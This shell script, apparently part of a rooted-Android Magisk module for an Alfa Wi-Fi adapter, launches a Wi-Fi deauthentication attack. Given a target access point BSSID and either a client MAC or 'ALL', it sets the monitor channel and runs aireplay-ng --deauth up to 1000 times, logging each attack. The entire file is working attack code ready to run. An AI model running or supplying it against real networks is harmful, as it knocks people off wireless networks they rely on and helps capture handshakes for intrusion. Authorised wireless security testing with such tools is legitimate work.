#!/system/bin/sh
. /data/adb/modules/alfa-mt76/backend/env.sh
BSSID=$1
CLIENT=$2
COUNT=$3
CH=$4
valid_bssid "$BSSID" || { echo "result=fail"; echo "msg=BSSID no valido"; exit 0; }
case "$COUNT" in ''|*[!0-9]*) COUNT=20 ;; esac
if [ "$COUNT" -lt 1 ]; then COUNT=1; fi
if [ "$COUNT" -gt 1000 ]; then COUNT=1000; fi
if [ "$CLIENT" != "ALL" ]; then
  valid_bssid "$CLIENT" || { echo "result=fail"; echo "msg=Cliente no valido"; exit 0; }
fi
[ -d /sys/class/net/mon0 ] || { echo "result=fail"; echo "msg=Sin interfaz monitor"; exit 0; }
if valid_channel "$CH"; then
  "$BIN/iw" dev mon0 set channel "$CH" 2>/dev/null
fi
if [ "$CLIENT" = "ALL" ]; then
  OUT=$(timeout 60 "$BIN/aireplay-ng" --deauth "$COUNT" -a "$BSSID" mon0 2>&1 | tail -4)
  log "deauth x$COUNT to AP $BSSID (broadcast)"
else
  OUT=$(timeout 60 "$BIN/aireplay-ng" --deauth "$COUNT" -a "$BSSID" -c "$CLIENT" mon0 2>&1 | tail -4)
  log "deauth x$COUNT to client $CLIENT of $BSSID"
fi
echo "result=ok"
echo "sent=$COUNT"
echo "$OUT"
